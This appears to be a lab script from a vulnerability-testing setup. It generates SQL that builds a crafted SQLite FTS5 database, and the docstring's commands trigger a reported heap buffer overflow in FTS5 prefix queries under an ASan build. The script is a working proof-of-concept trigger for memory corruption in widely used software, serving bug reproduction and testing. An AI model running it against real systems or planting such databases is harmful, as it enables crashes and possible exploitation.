#!/usr/bin/env python3
"""Genere le SQL du reproducteur public de CVE-2026-154740 (« Heap buffer overflow in
FTS5 prefix queries », Q7, forum SQLite 3004005afe, 2026-12-16).

Sortie : instructions SQL de construction de la base (sans le SELECT final).
Pour creer q7.db avec le CLI SQLite 3.54.0 compile par lab/sqlite/run_tests.sh :

  (printf '.bail off\\n.open q7.db\\n'; python3 q7_prefix_gen.py) | sqlite3_354

Puis, pour verifier le declenchement sur une connexion neuve :

  printf ".bail off\\n.open q7.db\\nSELECT count(*) FROM ft('a*');\\n" | sqlite3_asan

Version piégée pour VACUUM : voir q7_vacuum_trap.sql et ../logs/vacuum_asan_cve-2026-154740.log.
"""
n = 216
cols = ",".join(f"c{i}" for i in range(n))
rows = ",".join(f"({5 + i * (i + 1) // 2},'ab')" for i in range(n))
extra = ",".join(
    "CASE WHEN dr.i=2 AND vv.term='aa' THEN "
    "replace(hex(zeroblob(126)),'00','x ')||"
    f"replace(hex(zeroblob({64 + (i == n - 1)})),'00','aa ') END"
    for i in range(1, n)
)
print(f"""
CREATE VIRTUAL TABLE ft USING fts5({cols},pad,last,content='');
INSERT INTO ft(rowid,c0) VALUES(3,'aa'),(4,'zz');
INSERT INTO ft(rowid,last) VALUES {rows};
INSERT INTO ft(rowid,c0) VALUES(1000000,replace(hex(zeroblob(270)),'00','ab '));
CREATE VIRTUAL TABLE vv USING fts5vocab(ft,instance);
CREATE TABLE dr(i INTEGER PRIMARY KEY,low TEXT);
INSERT INTO dr VALUES(1,'zz'),(2,'a');
BEGIN;
INSERT INTO ft(rowid,ft,{cols})
SELECT CASE WHEN dr.i=1 THEN 2 ELSE 3 END,
       CASE WHEN dr.i=2 AND vv.term='a0' THEN 'delete' END,
       CASE WHEN dr.i=1 THEN 'a0 aa' WHEN vv.term='a0' THEN 'aa'
            ELSE 'aa '||replace(hex(zeroblob(125)),'00','x ')||
                 'aa '||replace(hex(zeroblob(63)),'00','aa ') END,
       {extra}
FROM dr CROSS JOIN vv WHERE vv.term>=dr.low LIMIT 3;
COMMIT;
""")
